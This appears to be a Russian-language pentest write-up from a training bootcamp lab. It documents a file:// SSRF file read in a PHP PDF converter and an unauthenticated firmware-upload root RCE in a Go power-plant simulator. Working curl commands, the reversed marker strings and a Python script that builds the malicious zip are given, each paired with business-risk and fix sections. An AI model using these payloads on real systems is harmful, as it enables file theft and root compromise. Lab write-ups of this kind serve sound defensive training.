# Bootcamp / задача [web] — 10.124.1.232

## Итог одной строкой
Два независимых пути компрометации на одном хосте: **чтение файлов на сервере** (`utils.edu.stf`,
`.237`) и **выполнение кода от root** (Go-симулятор на `.232:8080`).

---

## Цель A — `utils.edu.stf` (10.124.1.237): Local File Read через SSRF

### Что нашли
Форма «PDF converter» (`POST /convert.php`, **без аутентификации**) с двумя полями: `file` и `url`.
Параметр `url` уходит в `curl_init()` как есть:

```php
} elseif (isset($_REQUEST['url'])) {
    $ch = curl_init($_REQUEST['url']);           // ← пользовательский URL
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    $html = curl_exec($ch);
    curl_close($ch);
}
$mpdf = new \Mpdf\Mpdf(['tempDir' => './tmp']);
$mpdf->WriteHTML($html);
$mpdf->SetBasePath($_REQUEST['url'] ?? 'http://localhost/');
$mpdf->Output();
```

Нет ни белого списка схем, ни фильтра адресов → `file://` читает локальные файлы,
содержимое попадает в сгенерированный PDF и отдаётся клиенту.

### PoC (одна команда)
```bash
curl -s --resolve utils.edu.stf:80:10.124.1.237 \
  -X POST -F 'url=file:///etc/passwd' \
  http://utils.edu.stf/convert.php -o passwd.pdf
pdftotext passwd.pdf - | head
```
Ответ: `200 OK`, `Content-Type: application/pdf`, `Content-disposition: inline; filename="mpdf.pdf"`,
внутри — полный `/etc/passwd`.

### Что удалось прочитать
| Файл | Результат |
|---|---|
| `/etc/passwd` | ✅ полный список пользователей |
| `/etc/passwd-` | ✅ (резервная копия) |
| `/var/www/html/convert.php` | ✅ **исходный код** приложения |
| `/var/www/html/composer.json` | ✅ mPDF `^8.0`, ext-curl, ext-mbstring |
| `/var/www/html/vendor/composer/installed.json` | ✅ mPDF **v8.0.10** |
| `/etc/nginx/nginx.conf`, `/etc/nginx/sites-enabled/default` | ✅ конфигурация веб-сервера |
| `/etc/hosts`, `/etc/hostname`, `/etc/fstab`, `/proc/1/cmdline` | ✅ |
| `/var/log/nginx/access.log` | ✅ **лог доступа целиком** (см. ниже) |
| `/etc/php/7.3/fpm/php.ini`, `pool.d/www.conf` | ✅ |
| `/etc/shadow`, `/home/*/.ssh/id_rsa`, `/var/log/auth.log` | ⛔ нет прав (PDF пустой) |

### Побочные находки из лога доступа
`/var/log/nginx/access.log` показал запросы **других участников Bootcamp**
(`10.127.216.191`, `10.127.210.179` — адреса вне нашего scope, не трогали):
```
"GET /convert.php?url=file:///etc/passwd HTTP/1.1"
"GET /convert.php?url=file:///etc/nginx/sitesavailable/default HTTP/1.1"
"GET /convert.php?url=file:///etc/http/httpd.conf.tar.gz HTTP/1.1"
```
Плюс регулярный мониторинг из `10.159.3.25` (`Zabbix`, каждые 3 мин) — тоже вне scope.

### Почему HTTP-SSRF не сработал
Любой `http://`-адрес (включая `127.0.0.1` и собственный IP) → **500 ровно через 30 с**.
Значит исходящие HTTP-запросы из контейнера заблокированы; рабочий вектор — только `file://`.

### Business risk
- **Что за дыра:** неавторизованное чтение произвольных файлов на сервере (CWE-22/CWE-918).
- **Что теряет бизнес:** исходный код и конфигурация сервиса, список пользователей,
  полный журнал доступа. В журнале видны все клиенты и их запросы — утечка данных
  и конкурентная/партнёрская разведка. Стек (PHP 7.3 + mPDF 8.0.10) известен атакующему →
  подбор публичных эксплойтов идёт без «шума».
- **Фикс:** валидировать `url` по белому списку схем (`http`/`https`) и адресов,
  запретить `file://`, `gopher://`, `dict://`; проверять резолв IP на приватные диапазоны;
  `curl` — с `CURLOPT_PROTOCOLS`; не отдавать сгенерированный PDF без аутентификации;
  `open_basedir` для PHP; `SetBasePath` не брать из запроса.

---

## Цель B — Go-симулятор АЭС (10.124.1.232:8080): RCE от root

### Как нашли
Форма «Request for nuclear power plant capacity for legal entities», поле `temp`
(`min=0 max=100` — **валидация только в HTML**). Отправили переполнение:
```bash
curl -s -X POST -d 'temp=99999999999999999999' http://10.124.1.232:8080/
```
→ сервер отдал скрытую ветку:
```
Unexpected simulator behavior. Possible errors in the simulator firmware...
The firmware file is available at this link.
<form enctype="multipart/form-data" method="POST" action="/DNx4Vbb3bQbXstaUf9YkppEV">
    <input name="firmware" type="file"/>
```
`temp=-1` → «Cannot work with negative power values», `temp=abc` → `0 Watts` (тихий парсинг).

### Что это за ручка
- `/firmware` → **сам Go-бинарник симулятора** (2 618 144 Б, ELF x86-64, not stripped,
  Go 1.15.15, исходник `/home/user/standoff_go/simulator.go`).
- `POST /DNx4Vbb3bQbXstaUf9YkppEV` — загрузка «прошивки» (multipart, поле `firmware`).

### Реверс бинарника (`go tool objdump -s '^main.main$'`)
| Строка | Логика |
|---|---|
| 35 | `os.Stat("./firmware/update.zip")` — есть ли файл прошивки |
| 36 | `archive/zip.OpenReader("./firmware/update.zip")` |
| 42 | ищет запись с именем **`Cxg6mbHM8UQXuCwefEDJS3QR`** (24 символа), читает содержимое |
| 45 | ищет запись с именем **`sim.sh`**, читает содержимое |
| 49 | сравнивает содержимое первой записи с **`SJazau2GzHT7vaD7XdMq7zwC`** |
| 50 | `ioutil.WriteFile("./firmware/sim.sh", <sim.sh из архива>, 0777)` |
| 54 | если `update.zip` нет — читает `./firmware/1.txt` |
| 56 | `exec.Command("./firmware/sim.sh", <содержимое 1.txt>)` |
| 58–59 | stdout команды → `bytes.Buffer` → печатается в HTTP-ответ |

Итого: **загрузка zip → запись нашего скрипта как `./firmware/sim.sh` → его запуск от root**,
вывод команды возвращается в HTTP-ответе. Проверка «маркерной строки» — не защита:
она лежит в самом бинарнике, который отдаётся по `/firmware`.

### PoC
```python
# build zip: 2 записи — маркер + sim.sh
import zipfile
with zipfile.ZipFile("update.zip","w") as z:
    z.writestr("Cxg6mbHM8UQXuCwefEDJS3QR", "SJazau2GzHT7vaD7XdMq7zwC")
    z.writestr("sim.sh", "#!/bin/sh\nid\nhostname\n")
```
```bash
curl -s -F 'firmware=@update.zip;type=application/zip' \
  http://10.124.1.232:8080/DNx4Vbb3bQbXstaUf9YkppEV
```
Ответ (вывод нашей команды):
```
uid=0(root) gid=0(root) groups=0(root)
f3da28ed0d38
```
`pwd` = `/backend`; рядом `simulator` (2.6 МБ) и `firmware/{1.txt, firm.zip, sim.sh, update.zip}`.
Контейнер перезапускается между запросами (`HOSTNAME` меняется) — среда эфемерная.
`1.txt` = `100010000` — аргумент, который передаётся в `sim.sh` (штатный скрипт проверяет
`1000000 < $1 < 1000000000` и печатает «possibility of allocating power»).

### Гигиена стенда
После PoC штатный `sim.sh` **восстановлен** из оригинального `firmware/firm.zip` (548 Б),
сервис проверен: `temp=50` → обычный ответ «possibility of allocating power… 50005000 Watts».
Флага в контейнере нет (`grep -ri flag` по `/backend /opt /srv /app /tmp /home /etc` — пусто);
задача про **business risk**, а не про поиск строки.

### Business risk
- **Что за дыра:** неавторизованная загрузка «прошивки» с последующим выполнением
  кода от root (CWE-434 unrestricted upload → CWE-94/RCE). Плюс отсутствие
  серверной валидации `temp` (доверие к HTML-атрибутам `min/max`).
- **Что теряет бизнес:** полный контроль над системой, выдающей заключения о возможности
  выделения мощности. Подмена расчётов = мошеннические «официальные заявки»
  (в ответе выдаётся `simulation identifier` для официального обращения), утечка данных
  клиентов, простой сервиса. Root в контейнере → доступ к внутренней сети и к соседним
  сервисам платформы.
- **Фикс:** убрать загрузку исполняемых артефактов из веба; если обновление прошивки
  реально нужно — только аутентифицированный админ-интерфейс, подпись артефакта
  (Ed25519) и проверка подписи до распаковки, запуск от непривилегированного пользователя,
  read-only ФС, никаких `os/exec` из веб-процесса. Валидировать `temp` на сервере
  (`int` диапазон), не полагаться на `min`/`max` в HTML.

---

## Хронология (26.12.2026)
| Время | Шаг |
|---|---|
| 20:27 | VPN поднят (`tun0 10.127.214.114/18`), маршруты `10.124.0.0/16` |
| 20:29 | ping-sweep /27 → 14 хостов up |
| 20:33 | порт-скан top-100 → 21 сервис на 12 хостах |
| 20:38 | **AXFR с `10.124.1.240`** → полная карта домена `edu.stf` |
| 20:40 | заголовки/title по 11 vhost'ам |
| 20:45 | `utils.edu.stf` → форма PDF-конвертера, поле `url` |
| 20:55 | `url=file:///etc/passwd` → **200 + PDF с содержимым файла** (LFR) |
| 20:57 | чтение исходника `convert.php` (причина дыры в 1 строке) |
| 21:09 | `.232:8080` → переполнение `temp` → скрытая ветка «firmware update» |
| 21:11 | `/firmware` = Go-бинарник 2.6 МБ, реверс `main.main` |
| 21:22 | zip с маркером + `sim.sh` → **RCE от root**, `uid=0(root)` |
| 21:29 | штатный `sim.sh` восстановлен, сервис проверен — работает |
